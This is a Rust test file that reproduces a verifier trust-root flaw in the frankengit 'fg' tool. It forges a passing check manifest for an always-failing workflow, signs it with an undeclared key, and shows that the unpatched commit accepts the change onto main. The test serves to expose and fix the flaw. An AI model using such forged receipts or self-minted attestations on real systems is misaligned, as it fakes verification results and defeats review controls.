#![forbid(unsafe_code)]

//! Test-first reproducer for `frankengit-agent-verifier-trust-root-iwv2p` (AC 1).
//!
//! Proves through the real compiled `fg` binary in BOTH SHA-1 and SHA-256 that
//! on the parent commit (`5061a3dd5`), ONE local user can:
//! 1. Generate ONE undeclared Ed25519 key (never enrolled in canonical state);
//! 2. Write an invented passing candidate manifest (`check_succeeded: true`,
//!    `check_exit_code: 0`, invented `check_report_sha256`) for a repository
//!    workflow (`fail.yml`) that unconditionally executes `exit 1`;
//! 3. Sign that invented manifest with `fg agent verify-ecc` (which signs
//!    anything it is handed with `upheld: true` and derives synthetic
//!    "independent" party facts from the key itself);
//! 4. Call `fg agent task native execute-ecc` with that undeclared key and
//!    invented manifest (omitting producer and sponsor keys) and commit to
//!    `refs/heads/main` with exit code `0` and `independent_verifier_count: 1`.
//!
//! Commit 2 replaces this expectation with fail-closed refusals plus the full
//! AC 1–9 permitted/refusal/MCP/crash/property test matrix.

#[cfg(target_os = "linux")]
mod linux_verifier_trust_root_reproducer {
    use std::fs;
    use std::path::{Path, PathBuf};
    use std::process::{Command, Output};
    use std::sync::atomic::{AtomicU64, Ordering};
    use std::time::Duration;

    use fgit_authority::IdempotencyKey;
    use fgit_forge::initial_commit::InitialCommitPlan;
    use fgit_forge::patch::PatchLimits;
    use fgit_forge::preparation::MergeMetadata;
    use fgit_node::{
        GitDaemonSessionTimeout, LoopbackReceiveSession, NodeConfig, NodeRequestContext, OneNode,
    };
    use fgit_schema::json::{self, Value, number, object, text};
    use fgit_types::{
        DecisionOutcome, GitHashAlgorithm as Format, HeadGeneration, PrincipalId, RefName,
        RepositoryId, RepositoryIncarnationId, TenantId,
    };

    const TENANT: TenantId = TenantId::from_bytes([0xb1; 16]);
    const REPO: RepositoryId = RepositoryId::from_bytes([0xb2; 16]);
    const OWNER: PrincipalId = PrincipalId::from_bytes([0xb3; 16]);
    const UNDECLARED_SEED: [u8; 32] = [0x99; 32];
    const APPROVAL_ROOT_HEX: &str =
        "5555555555555555555555555555555555555555555555555555555555555555";
    const ISSUER_KEY_HEX: &str = "7777777777777777777777777777777777777777777777777777777777777777";
    const INVENTED_REPORT_SHA256: &str =
        "abababababababababababababababababababababababababababababababab";

    struct TempDir {
        path: PathBuf,
    }

    impl TempDir {
        fn new(tag: &str) -> Self {
            static SEQ: AtomicU64 = AtomicU64::new(1);
            let seq = SEQ.fetch_add(1, Ordering::Relaxed);
            let path = std::env::temp_dir().join(format!(
                "fgit-iwv2p-repro-{tag}-{}-{seq}",
                std::process::id()
            ));
            let _ = fs::remove_dir_all(&path);
            fs::create_dir_all(&path).expect("create temp dir");
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                fs::set_permissions(&path, fs::Permissions::from_mode(0o700)).expect("chmod 0700");
            }
            Self { path }
        }

        fn path(&self) -> &Path {
            &self.path
        }
    }

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.path);
        }
    }

    fn hex_lower(bytes: &[u8]) -> String {
        let mut out = String::with_capacity(bytes.len() * 2);
        for b in bytes {
            use std::fmt::Write as _;
            let _ = write!(out, "{b:02x}");
        }
        out
    }

    fn write_private_0600(path: &Path, content: &[u8]) {
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).expect("create parent");
        }
        fs::write(path, content).expect("write private file");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(path, fs::Permissions::from_mode(0o600)).expect("chmod 0600");
        }
    }

    fn make_private_dir(path: &Path) {
        fs::create_dir_all(path).expect("create private dir");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(path, fs::Permissions::from_mode(0o700)).expect("chmod 0700");
        }
    }

    fn cmd_req(node: &OneNode) -> NodeRequestContext {
        node.command_request_context(Some(
            GitDaemonSessionTimeout::try_new(Duration::from_secs(60)).expect("timeout"),
        ))
    }

    fn main_ref() -> RefName {
        RefName::try_new(b"refs/heads/main").expect("main ref")
    }

    fn seed_repo_with_failing_workflow(
        scratch: &TempDir,
        format: Format,
    ) -> (PathBuf, RepositoryIncarnationId, InitialCommitPlan) {
        let storage = scratch.path().join("node");
        let cfg = NodeConfig::new(storage.clone(), TENANT, REPO)
            .with_object_format(format)
            .with_worker_threads(2);
        let (mut node, _) = OneNode::init_with_agent_revocations(cfg).expect("init node");
        node.bring_into_service(HeadGeneration::FIRST)
            .expect("bring into service");

        let fail_wf = "name: always-fail\non: push\njobs:\n  fail_check:\n    runs-on: fgit-trusted-local\n    steps:\n      - run: exit 1\n";
        let probe_wf = "name: probe-stage\non: push\njobs:\n  probe:\n    runs-on: fgit-trusted-local\n    steps:\n      - run: true\n";
        let initial_patch = format!(
            "diff --git a/src/lib.rs b/src/lib.rs\n\
             new file mode 100644\n\
             --- /dev/null\n\
             +++ b/src/lib.rs\n\
             @@ -0,0 +1 @@\n\
             +pub fn status() -> &'static str {{ \"before\" }}\n\
             diff --git a/fail.yml b/fail.yml\n\
             new file mode 100644\n\
             --- /dev/null\n\
             +++ b/fail.yml\n\
             @@ -0,0 +1,7 @@\n\
             {}\
             diff --git a/probe.yml b/probe.yml\n\
             new file mode 100644\n\
             --- /dev/null\n\
             +++ b/probe.yml\n\
             @@ -0,0 +1,7 @@\n\
             {}",
            fail_wf
                .lines()
                .map(|line| format!("+{line}\n"))
                .collect::<String>(),
            probe_wf
                .lines()
                .map(|line| format!("+{line}\n"))
                .collect::<String>()
        );
        let metadata = MergeMetadata {
            author: "Seed Author <seed@example.invalid>".into(),
            committer: "Seed Author <seed@example.invalid>".into(),
            timestamp: 1_700_000_000,
            message: b"seed repo with failing workflow\n".to_vec(),
        };
        let req = cmd_req(&node);
        let (_, plan, bundle) = node
            .runtime()
            .block_on(node.prepare_trusted_initial_patch_in(
                &req,
                &main_ref(),
                initial_patch.as_bytes(),
                &metadata,
                PatchLimits::default(),
                None,
            ))
            .expect("prepare initial patch");
        let session = LoopbackReceiveSession::authenticated(
            OWNER,
            IdempotencyKey::new(b"iwv2p-seed".to_vec()).expect("key"),
        );
        let admitted = node
            .runtime()
            .block_on(node.apply_initial_patch_bundle_durable_in(
                &req,
                &session,
                &main_ref(),
                plan.commit,
                bundle.bytes(),
                Default::default(),
            ))
            .expect("apply initial bundle");
        assert!(matches!(
            admitted.commands[0].terminal.outcome,
            DecisionOutcome::Committed { .. }
        ));
        let inc = node.repository_incarnation_id();
        node.shutdown().expect("shutdown seeded node");
        (storage, inc, plan)
    }

    fn edit_patch_text() -> &'static str {
        "diff --git a/src/lib.rs b/src/lib.rs\n\
         --- a/src/lib.rs\n\
         +++ b/src/lib.rs\n\
         @@ -1 +1 @@\n\
         -pub fn status() -> &'static str { \"before\" }\n\
         +pub fn status() -> &'static str { \"self_approved_despite_failing_workflow\" }\n"
    }

    fn run_fg(args: &[String]) -> Output {
        Command::new(env!("CARGO_BIN_EXE_fg"))
            .args(args)
            .output()
            .expect("spawn fg")
    }

    fn parse_json(bytes: &[u8]) -> json::Object {
        let limits = json::Limits {
            input: 262_144,
            depth: 32,
            nodes: 8_192,
            items: 512,
            string: 131_072,
        };
        json::parse_with(bytes, limits)
            .expect("parse json output")
            .object()
            .expect("json object")
            .clone()
    }

    fn run_fg_ok_json(args: &[String]) -> json::Object {
        let out = run_fg(args);
        assert!(
            out.status.success(),
            "fg {:?} failed (code {:?}):\nstdout={}\nstderr={}",
            args,
            out.status.code(),
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        parse_json(&out.stdout)
    }

    fn str_field<'a>(obj: &'a json::Object, key: &str) -> &'a str {
        obj.get(key)
            .and_then(Value::text)
            .unwrap_or_else(|| panic!("missing string field {key} in {obj:?}"))
    }

    fn u64_field(obj: &json::Object, key: &str) -> u64 {
        obj.get(key)
            .and_then(Value::unsigned)
            .unwrap_or_else(|| panic!("missing u64 field {key} in {obj:?}"))
    }

    fn run_ac1_attack(format: Format) {
        let scratch = TempDir::new(format.as_str());
        let (storage, inc, seed_plan) = seed_repo_with_failing_workflow(&scratch, format);
        let task_dir = scratch.path().join("task");
        let stage_journal_dir = scratch.path().join("journal-stage");
        let exec_journal_dir = scratch.path().join("journal-exec");
        make_private_dir(&task_dir);
        make_private_dir(&stage_journal_dir);
        make_private_dir(&exec_journal_dir);

        let patch_path = scratch.path().join("change.patch");
        write_private_0600(&patch_path, edit_patch_text().as_bytes());

        // Step 1: obtain the deterministic ECC/closure coordinates (workflow_path
        // does not even enter subject_id on current HEAD).
        let probe_spec_path = scratch.path().join("probe-spec.json");
        let probe_spec = object([
            ("reference", text("refs/heads/main")),
            ("expected_commit", text(seed_plan.commit.to_string())),
            (
                "read_paths",
                Value::Array(vec![text("src"), text("fail.yml"), text("probe.yml")]),
            ),
            ("write_paths", Value::Array(vec![text("src/lib.rs")])),
            ("workflow_path", text("probe.yml")),
            ("author", text("Solo Attacker <solo@example.invalid>")),
            ("committer", text("Solo Attacker <solo@example.invalid>")),
            ("timestamp", number(1_700_000_100)),
            ("message", text("self-approved change\n")),
            ("idempotency_key", text("iwv2p-ac1-attack-1")),
            ("run_id", number(42)),
            ("approval_root", text(APPROVAL_ROOT_HEX)),
            ("issuer_key_hex", text(ISSUER_KEY_HEX)),
        ]);
        write_private_0600(
            &probe_spec_path,
            probe_spec
                .encode(65_536)
                .expect("encode probe spec")
                .as_bytes(),
        );

        let staged_manifest_path = scratch.path().join("staged-manifest.json");
        let stage_args = vec![
            "agent".into(),
            "task".into(),
            "native".into(),
            "execute-ecc".into(),
            storage.display().to_string(),
            TENANT.to_string(),
            REPO.to_string(),
            task_dir.display().to_string(),
            "--trusted-local".into(),
            "--sponsor".into(),
            OWNER.to_string(),
            "--expected-incarnation".into(),
            inc.to_string(),
            "--object-format".into(),
            format.as_str().into(),
            "--execution-spec".into(),
            probe_spec_path.display().to_string(),
            "--patch-file".into(),
            patch_path.display().to_string(),
            "--journal-dir".into(),
            stage_journal_dir.display().to_string(),
            "--stage-candidate-only".into(),
            "--candidate-manifest-out".into(),
            staged_manifest_path.display().to_string(),
        ];
        let stage_resp = run_fg_ok_json(&stage_args);
        let staged_raw = fs::read(&staged_manifest_path).expect("read staged manifest");
        let staged_obj = parse_json(&staged_raw);

        // Step 2: ONE local user fabricates a passing candidate manifest for
        // `fail.yml` (whose real workflow executes `exit 1`) with an invented
        // `check_report_sha256`, and signs it with ONE undeclared Ed25519 key.
        let forged_manifest = object([
            ("schema", text("frankengit.agent_candidate_manifest.v1")),
            ("schema_version", number(1)),
            ("tenant_id", text(str_field(&staged_obj, "tenant_id"))),
            (
                "repository_id",
                text(str_field(&staged_obj, "repository_id")),
            ),
            (
                "hash_algorithm",
                text(str_field(&staged_obj, "hash_algorithm")),
            ),
            ("ecc_id", text(str_field(&stage_resp, "ecc_id"))),
            ("base_head_id", text(str_field(&stage_resp, "base_head_id"))),
            (
                "base_head_display",
                text(str_field(&staged_obj, "base_head_display")),
            ),
            (
                "proposed_closure_root",
                text(str_field(&stage_resp, "proposed_closure_root")),
            ),
            (
                "source_commit_oid",
                text(str_field(&staged_obj, "source_commit_oid")),
            ),
            (
                "candidate_commit_oid",
                text(str_field(&stage_resp, "candidate_commit")),
            ),
            (
                "candidate_tree_oid",
                text(str_field(&stage_resp, "candidate_tree")),
            ),
            ("check_command_label", text("fail.yml")),
            (
                "check_workflow_blob_hex",
                text(str_field(&staged_obj, "check_workflow_blob_hex")),
            ),
            ("check_exit_code", number(0)),
            ("check_succeeded", Value::Bool(true)),
            ("check_report_sha256", text(INVENTED_REPORT_SHA256)),
            ("check_processes_reaped", number(1)),
            ("check_workspaces_closed", Value::Bool(true)),
            (
                "check_containment_note",
                text("forged_passing_receipt_for_failing_workflow"),
            ),
        ]);
        let forged_manifest_path = scratch.path().join("forged-manifest.json");
        write_private_0600(
            &forged_manifest_path,
            forged_manifest
                .encode(65_536)
                .expect("encode forged manifest")
                .as_bytes(),
        );

        let undeclared_key_path = scratch.path().join("undeclared-verifier.key");
        write_private_0600(&undeclared_key_path, hex_lower(&UNDECLARED_SEED).as_bytes());
        let attestation_path = scratch.path().join("self-minted-attestation.json");
        let verify_args = vec![
            "agent".into(),
            "verify-ecc".into(),
            "--verifier-key-file".into(),
            undeclared_key_path.display().to_string(),
            "--candidate-manifest".into(),
            forged_manifest_path.display().to_string(),
            "--output".into(),
            attestation_path.display().to_string(),
        ];
        let _ = run_fg_ok_json(&verify_args);

        // Step 3: Execute against `fail.yml` with the forged manifest and
        // undeclared key, omitting producer and sponsor public keys.
        let fail_spec_path = scratch.path().join("fail-spec.json");
        let fail_spec = object([
            ("reference", text("refs/heads/main")),
            ("expected_commit", text(seed_plan.commit.to_string())),
            (
                "read_paths",
                Value::Array(vec![text("src"), text("fail.yml"), text("probe.yml")]),
            ),
            ("write_paths", Value::Array(vec![text("src/lib.rs")])),
            ("workflow_path", text("fail.yml")),
            ("author", text("Solo Attacker <solo@example.invalid>")),
            ("committer", text("Solo Attacker <solo@example.invalid>")),
            ("timestamp", number(1_700_000_100)),
            ("message", text("self-approved change\n")),
            ("idempotency_key", text("iwv2p-ac1-attack-1")),
            ("run_id", number(42)),
            ("approval_root", text(APPROVAL_ROOT_HEX)),
            ("issuer_key_hex", text(ISSUER_KEY_HEX)),
        ]);
        write_private_0600(
            &fail_spec_path,
            fail_spec
                .encode(65_536)
                .expect("encode fail spec")
                .as_bytes(),
        );

        let exec_args = vec![
            "agent".into(),
            "task".into(),
            "native".into(),
            "execute-ecc".into(),
            storage.display().to_string(),
            TENANT.to_string(),
            REPO.to_string(),
            task_dir.display().to_string(),
            "--trusted-local".into(),
            "--sponsor".into(),
            OWNER.to_string(),
            "--expected-incarnation".into(),
            inc.to_string(),
            "--object-format".into(),
            format.as_str().into(),
            "--execution-spec".into(),
            fail_spec_path.display().to_string(),
            "--patch-file".into(),
            patch_path.display().to_string(),
            "--journal-dir".into(),
            exec_journal_dir.display().to_string(),
            "--candidate-manifest".into(),
            forged_manifest_path.display().to_string(),
            "--verifier-attestation".into(),
            attestation_path.display().to_string(),
        ];
        let exec_resp = run_fg_ok_json(&exec_args);
        assert_eq!(
            str_field(&exec_resp, "outcome"),
            "committed",
            "AC 1 baseline reproducer ({format}): expected vulnerable parent commit to commit with undeclared key + forged passing manifest"
        );
        let log_json = str_field(&exec_resp, "execution_log_json");
        let log_obj = parse_json(log_json.as_bytes());
        assert_eq!(
            u64_field(&log_obj, "independent_verifier_count"),
            1,
            "AC 1 baseline reproducer ({format}): expected vulnerable parent commit to report independent_verifier_count=1 for undeclared key"
        );
    }

    #[test]
    fn ac1_reproducer_undeclared_key_and_forged_manifest_commit_on_parent_sha1() {
        run_ac1_attack(Format::Sha1);
    }

    #[test]
    fn ac1_reproducer_undeclared_key_and_forged_manifest_commit_on_parent_sha256() {
        run_ac1_attack(Format::Sha256);
    }
}
